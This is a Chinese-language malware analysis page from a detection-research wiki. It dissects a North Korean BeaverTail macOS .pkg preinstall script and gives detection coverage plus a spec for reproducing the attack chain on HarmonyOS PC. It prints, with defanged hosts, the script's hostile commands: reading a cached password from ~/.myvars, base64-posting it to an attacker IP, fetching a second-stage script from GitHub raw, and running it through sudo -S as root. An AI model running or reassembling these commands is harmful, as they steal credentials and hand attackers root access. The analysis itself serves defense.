---
title: "[sample] BeaverTail_PreinstallSudo_247fdba5（朝鲜Contagious Interview .pkg preinstall脚本窃取缓存口令并sudo提权）"
category: APT攻击
platform: macOS
family: BeaverTail
sha256: 247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50
first_seen: 2025-09-11
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\247fdba5fbfd076d\\247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.sh"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.zip"
attack_surface: ["macOS-pkg-preinstall-script", "cached-credential-exfil"]
coercion_mechanisms: ["fake-job-interview-pkg", "reused-cached-password"]
evasion_techniques: ["github-raw-stage2-hosting", "cached-env-file-password-theft"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, APT攻击, BeaverTail]
created: 2026-12-06
updated: 2026-12-06
track: APT攻击
source_pool: live_malwarebazaar
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
behavior_5class: "其他社工投递"
harmony_demo_mapping: "其他社工投递（APT 安装器投递链）：模拟假面试/视频更新 .pkg 触发安装脚本静默执行，读取本地缓存的凭据文件并 base64 外传，再下载二阶段脚本以高权限后台执行；鸿蒙 PC 侧用安装向导 + ohos.permission.ACCESS_USER_FULL_DISK 等效文件访问 + 后台命令执行复现，sudo -S 提权环节以特权安装上下文模拟（鸿蒙无 sudo）"
---
# [sample] BeaverTail_PreinstallSudo_247fdba5（朝鲜Contagious Interview .pkg preinstall脚本窃取缓存口令并sudo提权）

> **一句话核心结论**：2025-09-11 捕获的朝鲜 DPRK Contagious Interview（BeaverTail/FlexibleFerret）macOS `.pkg` 预安装脚本（404 B），读取前序假密码弹窗缓存于 `~/.myvars` 中的明文系统口令并 Base64 外传至 `172[.]86[.]93[.]139:3000/pawr/`，随即滥用该口令静默 `sudo` 提权执行托管于 GitHub 的二阶段载荷 `downx64.sh`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| SHA-256 | `247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50` |
| 威胁家族 / 平台 | **BeaverTail** / macOS |
| 捕获日期（MalwareBazaar） | `2025-09-11` |
| 归属主线 / 挂接母页 | APT攻击 / [[[APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密]] |
| 原始样本名 / 体积 | `preinstall` / `404` 字节 |
| 本地样本实体路径 | [247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.sh](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/247fdba5fbfd076d/247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.sh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\247fdba5fbfd076d\247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.sh`) |
| 本地加密归档包（密码 `infected`） | [247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.zip`) |

## 2. 实测逆向证据与攻击手法剖析

- **串联“假密码框 → 静默 root 提权”的实证切片**：脚本仅 9 行，首步加载用户主目录隐藏文件 `~/.myvars` 读取环境变量 `$MY_PASWOR`（由同一攻击链前序假面试/视频修复弹窗采集并写入），证实 macOS 密码框诱导不仅用于解密钥匙串，更直接服务于 APT 后渗透 root 提权。
- **双通道外传与合法代码托管投递**：先将口令经 Base64 编码后通过 HTTP POST 静默回传至硬编码 IP `172[.]86[.]93[.]139:3000/pawr/`，再以定制 User-Agent `206` 从 GitHub 仓库（`raw[.]githubusercontent[.]com/RominaMabelRamirez/dify/refs/heads/bai/api/downx64.sh`，借热门开源 AI 框架 `dify` 命名掩护）下载二阶段脚本至 `/var/tmp/downx64.sh`。
- **无交互 root 提权落地**：通过管道将窃得的 `$MY_PASWOR` 喂入 `sudo -S` 赋予可执行权限并后台以 root 身份启动二阶段载荷，全程不再触发任何系统提权弹窗。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | `.pkg` preinstall 脚本含读取 `~/.myvars` 口令外传至公网 IP 端口 + 从 GitHub raw 拉取 `/var/tmp/*.sh` + `sudo -S` 管道提权 | **直接命中** |
| `HSDR` | 监测安装器子进程向公网明文 IP 外传数据、写入 `/var/tmp/` 及非交互式 `sudo -S` 提权链 | **直接命中** |
| `3B-Agent` | 在前置假面试视频会议报错/安装器引导阶段阻断可疑 `.pkg` 安装与口令输入 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_pkg_installer_script`, `macos_cached_password_theft`, `macos_sudo_privesc`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`fake_job_interview_pkg_installer`, `prior_password_prompt_harvest_reuse`
- **对抗规避手法（`evasion_techniques`）**：`cached_env_file_password_exfil`, `github_raw_stage2_hosting`, `non_interactive_sudo_stdin_escalation`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 全明文脚本包含读取缓存口令和 sudo -S 管道执行等强静态特征，SG 文本规则可直接命中；样本无 UI 密码框，因此不构成密码弹窗欺骗面。
- **落盘二进制精确校验**：`SHA-256 = 247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/247fdba5fbfd076d/247fdba5fbfd076d9c530d937406aa097d6794b9af26bfc64bf6ea765ed51a50.sh)

**实证复核摘要**：字节级确认 404 B preinstall 脚本完成缓存口令外传与 sudo -S 提权投递二阶段，但脚本不含任何 UI 密码弹窗或登录框；按严苛口径应剥离出密码框诱导子轨，定性为无界面静默窃密投递器。

**本地磁盘实测证据锚点**：
- 404 B 全明文 bash 脚本：source ~/.myvars 读取 $MY_PASWOR，Base64 编码后 POST 至 hxxp://172[.]86[.]93[.]139:3000/pawr/。
- 以 echo $MY_PASWOR | sudo -S 进行非交互提权，执行从 hxxps://raw[.]githubusercontent[.]com/RominaMabelRamirez/dify/refs/heads/bai/api/downx64[.]sh 下载的二阶段脚本。

**自查纠偏记录（较旧版报告修正项）**：
- MD 将该样本归入假密码弹窗的缓存口令复用链；但脚本本身没有任何 UI 密码框或登录框，属于无界面后台窃密投递器，应按静默窃密子轨重分类。
- E8-MISSING-SOURCE-POOL 标记成立：节选 frontmatter 中无 source_pool 字段。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`其他社工投递`
- **方案 A 归属赛道**：`APT攻击`（细分类型：`apt_spearphish_chain`）
- **对应鸿蒙 PC 模拟目标**：其他社工投递（APT 安装器投递链）：模拟假面试/视频更新 .pkg 触发安装脚本静默执行，读取本地缓存的凭据文件并 base64 外传，再下载二阶段脚本以高权限后台执行；鸿蒙 PC 侧用安装向导 + ohos.permission.ACCESS_USER_FULL_DISK 等效文件访问 + 后台命令执行复现，sudo -S 提权环节以特权安装上下文模拟（鸿蒙无 sudo）
- **界面诱骗规格（UI 复现要素）**：[实测字节] 本样本为 404 字节明文 bash，无自绘窗口、标题、图标、按钮或弹窗文案；[MD 记载/同族参考] 其作为朝鲜 Contagious Interview 假面试 .pkg 的 preinstall 脚本，由 macOS 系统 Installer 在管理员授权后静默执行；鸿蒙复现时用系统安装向导 + 假面试/视频更新包名承载，脚本侧只做静默凭据读取与外传，不设自绘弹窗

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): [同族参考] 朝鲜 Contagious Interview 以假面试/视频更新 .pkg 诱导下载安装；[实测字节] 本样本为 .pkg 内执行的 bash（404 字节），由系统安装流程在授权后自动运行
- Step 2 (身份伪装/绕过): [实测字节] 脚本 source ~/[.]myvars 读取此前缓存的凭据变量 $MY_PASWOR，借用系统安装器进程静默执行，无二次确认
- Step 3 (诱骗界面与交互): [同族参考] 前置链以假面试报错/假密码框骗取用户密码并写入 ~/.myvars；本脚本字节内无任何 UI
- Step 4 (关键系统API/命令调用): [实测字节] bpaswor=$(echo -n $MY_PASWOR | base64)；curl -X POST -H "Content-Type: text/plain" --data $bpaswor hxxp://172[.]86[.]93[.]139:3000/pawr/；curl -sk -A 206 -o /var/tmp/downx64[.]sh hxxps://raw[.]githubusercontent[.]com/RominaMabelRamirez/dify/refs/heads/bai/api/downx64[.]sh；echo $MY_PASWOR | sudo -S chmod +x /var/tmp/downx64[.]sh；echo $MY_PASWOR | sudo -S sh /var/tmp/downx64[.]sh &
- Step 5 (窃密/持久化/外传): [实测字节] 缓存口令 base64 外传至 172[.]86[.]93[.]139:3000，二阶段 downx64.sh 以 root 权限后台执行；后续持久化与窃密载荷不在本 404 字节内

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- bash 明文：source ~/[.]myvars 读取缓存凭据变量 $MY_PASWOR（404 字节 text_preview 全文可见）
- curl -X POST -H "Content-Type: text/plain" --data $bpaswor hxxp://172[.]86[.]93[.]139:3000/pawr/（base64 缓存口令外传）
- curl -sk -A 206 -o /var/tmp/downx64[.]sh hxxps://raw[.]githubusercontent[.]com/RominaMabelRamirez/dify/refs/heads/bai/api/downx64[.]sh（GitHub raw 二阶段下载）
- echo $MY_PASWOR | sudo -S chmod +x /var/tmp/downx64[.]sh 与 echo $MY_PASWOR | sudo -S sh /var/tmp/downx64[.]sh &（sudo -S 免交互提权执行）

> **静态 vs 动态边界诚实声明**：404 字节 bash 全明文，缓存口令读取、base64 外传、GitHub raw 下载与 sudo -S 提权执行均为字节级实证；本脚本无弹窗/权限提示明文，pt_dossier（family_reference_only）的 PWD_DIALOG/TCC_PERM/A11Y_DOMINO 与行为1A/2/4 属 BeaverTail 家族参考，未冒充本脚本直出；外层 .pkg 诱饵与前置密码骗取环节依赖同族/MD 记载。
<!-- HARMONYOS_REPRO_END -->
